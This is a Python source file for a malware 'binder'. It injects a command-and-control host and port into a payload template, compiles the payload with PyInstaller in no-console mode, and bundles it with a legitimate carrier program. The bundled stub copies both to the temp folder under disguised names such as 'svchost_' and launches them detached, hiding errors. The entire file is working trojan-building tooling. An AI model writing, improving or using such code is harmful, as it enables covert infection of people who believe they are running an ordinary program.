import os, shutil, subprocess, sys, uuid

HERE = os.path.dirname(os.path.abspath(__file__))
PAYLOAD_DIR = os.path.join(HERE, "..", "payloads", "exe")

STUB = r'''
import os, sys, shutil, subprocess, tempfile

def res(name):
    base = getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__)))
    return os.path.join(base, name)

def main():
    carrier = res("carrier.exe")
    payload = res("payload.exe")
    tmp = tempfile.gettempdir()
    cpath = os.path.join(tmp, "svchost_" + os.urandom(4).hex() + ".exe")
    ppath = os.path.join(tmp, "runtime_" + os.urandom(4).hex() + ".exe")
    try:
        shutil.copy2(carrier, cpath)
        shutil.copy2(payload, ppath)
        flags = 0
        if os.name == "nt":
            flags = subprocess.DETACHED_PROCESS | subprocess.CREATE_NEW_PROCESS_GROUP
        subprocess.Popen([cpath], creationflags=flags, close_fds=True)
        subprocess.Popen([ppath], creationflags=flags, close_fds=True)
    except Exception:
        pass

if __name__ == "__main__":
    main()
'''


def _pyinstaller(src, out_dir, name, add_data=None):
    exe = os.path.join(out_dir, name + (".exe" if os.name == "nt" else ""))
    cmd = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--noconfirm", "--clean",
        "--distpath", out_dir,
        "--workpath", os.path.join(out_dir, "_w"),
        "--specpath", os.path.join(out_dir, "_w"),
        "--name", name,
    ]
    for path, dest in (add_data or []):
        cmd += ["--add-data", f"{path}{os.pathsep}{dest}"]
    cmd.append(src)

    result = subprocess.run(cmd, capture_output=True, text=True)
    if result.returncode != 0:
        raise RuntimeError(
            f"PyInstaller failed\nSTDOUT:\n{result.stdout}\nSTDERR:\n{result.stderr}"
        )
    return exe


def _build_payload(payload_type, c2_host, c2_port, workdir):
    src = os.path.join(PAYLOAD_DIR, payload_type + ".py")
    with open(src, "r", encoding="utf-8") as f:
        code = f.read()
    code = code.replace("__C2_HOST__", c2_host).replace("__C2_PORT__", str(c2_port))
    tmp = os.path.join(workdir, "p_" + payload_type + ".py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(code)
    name = "pay_" + uuid.uuid4().hex[:6]
    return _pyinstaller(tmp, workdir, name)


def build_exe(carrier_path, payload_type, c2_host, c2_port, workdir):
    os.makedirs(workdir, exist_ok=True)
    payload_exe = _build_payload(payload_type, c2_host, c2_port, workdir)

    carrier_copy = os.path.join(workdir, "carrier.exe")
    shutil.copy2(carrier_path, carrier_copy)
    payload_copy = os.path.join(workdir, "payload.exe")
    shutil.copy2(payload_exe, payload_copy)

    stub_src = os.path.join(workdir, "stub.py")
    with open(stub_src, "w", encoding="utf-8") as f:
        f.write(STUB)

    name = "binder_" + uuid.uuid4().hex[:6]
    return _pyinstaller(
        stub_src, workdir, name,
        add_data=[(carrier_copy, "."), (payload_copy, ".")],
    )
